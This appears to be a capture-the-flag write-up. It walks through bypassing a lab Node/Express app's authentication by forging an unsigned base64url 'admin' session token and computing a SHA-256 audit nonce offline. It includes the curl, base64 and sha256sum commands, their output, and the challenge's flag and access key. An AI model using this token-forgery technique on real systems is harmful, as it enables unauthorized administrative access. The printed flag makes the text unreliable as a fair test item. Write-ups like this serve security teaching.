# Challenge 10 — Gus's Audit

**Target:** `10.20.3.242:8086`
**Flag:** `flag{fring_signed_nothing_trusted_everything}`
**Access Key:** `31679697ba818fc5531776559583cc0ae1bfcc1f5157d611361f60f0dfc229b2`

Every command and every block of output below was run for real against
the live app and the downloaded source — nothing is reconstructed from
memory.

---

## Step 1 — Get the source

```bash
curl -s http://10.20.3.242:8086/download -o source.zip
unzip source.zip -d extracted
```

Pulls down the app's own Node/Express backend so the token and session
logic can be read directly, rather than guessed at from the outside.

---

## Step 2 — Find the relevant functions

```bash
grep -rn "signToken\|requireSession\|auditNonce" extracted/
```

Output (trimmed to matches):

```
api/server.js:12:function signToken(user) {
api/server.js:24:function requireSession(req, res, next) {
api/server.js:35:function auditNonce(username, role) {
api/server.js:46:  res.json({ token: signToken({ name: req.body.username, role: user.role }), role: user.role });
api/server.js:49:app.post('/api/admin/report', requireSession, (req, res) => {
api/server.js:59:  const expected = auditNonce(req.session.sub || '', role);
```

---

## Step 3 — Read exactly what each function does

```bash
cat extracted/api/server.js
```

The three relevant pieces:

```js
function signToken(user) {
  // Legacy gateway mode. The production gateway was supposed to sign this
  // later, but this service still accepts the raw envelope for compatibility.
  return Buffer.from(JSON.stringify({
    sub: user.name,
    role: user.role,
    iss: 'fring-audit',
    aud: 'dashboard',
    legacy: true
  })).toString('base64url');
}

function requireSession(req, res, next) {
  const header = req.headers.authorization || '';
  if (!header.startsWith('Bearer ')) return res.status(401).json({ error: 'missing token' });
  try {
    req.session = JSON.parse(Buffer.from(header.slice(7), 'base64url').toString());
    next();
  } catch (e) {
    res.status(401).json({ error: 'bad token' });
  }
}

function auditNonce(username, role) {
  return crypto
    .createHash('sha256')
    .update(`${username}:${role}:pollos-audit-v2`)
    .digest('hex')
    .slice(0, 16);
}
```

`signToken` never actually signs anything — "session tokens" are just
plain JSON, base64url-encoded, with no HMAC and no secret key anywhere.
`requireSession` just base64url-decodes whatever's in the `Authorization`
header and trusts every field in it, including `role`. The only other
check, `auditNonce`, is a plain `sha256(f"{sub}:{role}:pollos-audit-v2")`
truncated to 16 hex characters — deterministic and fully computable
offline, since `pollos-audit-v2` is a fixed, non-secret string visible
right here in the source.

---

## Step 4 — Forge a token and compute the matching nonce

```bash
TOKEN=$(printf '{"sub":"attacker","role":"admin","iss":"fring-audit","aud":"dashboard","legacy":true}' | base64 -w 0 | tr '+/' '-_' | tr -d '=')
NONCE=$(printf 'attacker:admin:pollos-audit-v2' | sha256sum | cut -c1-16)
echo "TOKEN=$TOKEN"
echo "NONCE=$NONCE"
```

Output:

```
TOKEN=eyJzdWIiOiJhdHRhY2tlciIsInJvbGUiOiJhZG1pbiIsImlzcyI6ImZyaW5nLWF1ZGl0IiwiYXVkIjoiZGFzaGJvYXJkIiwibGVnYWN5Ijp0cnVlfQ
NONCE=67a416de506ccb32
```

The `-w 0` on `base64` stops it inserting line-wrap newlines into the
token (default base64 wraps at 76 chars, which would break it); the
`tr` commands convert standard base64 (`+`, `/`, `=` padding) into the
URL-safe variant (`-`, `_`, no padding) that `base64url` on the server
side actually expects.

---

## Step 5 — Hit the admin endpoint

```bash
curl -s -X POST http://10.20.3.242:8086/api/admin/report \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"auditNonce\":\"$NONCE\"}"
```

Output:

```json
{"accessKey":"31679697ba818fc5531776559583cc0ae1bfcc1f5157d611361f60f0dfc229b2","flag":"flag{fring_signed_nothing_trusted_everything}","note":"legacy unsigned session accepted","ok":true}
```

One request satisfies both server-side checks at once — a
correctly-shaped "session" claiming `role: admin`, and a nonce that
matches it — because neither check ever required a real secret to
begin with.
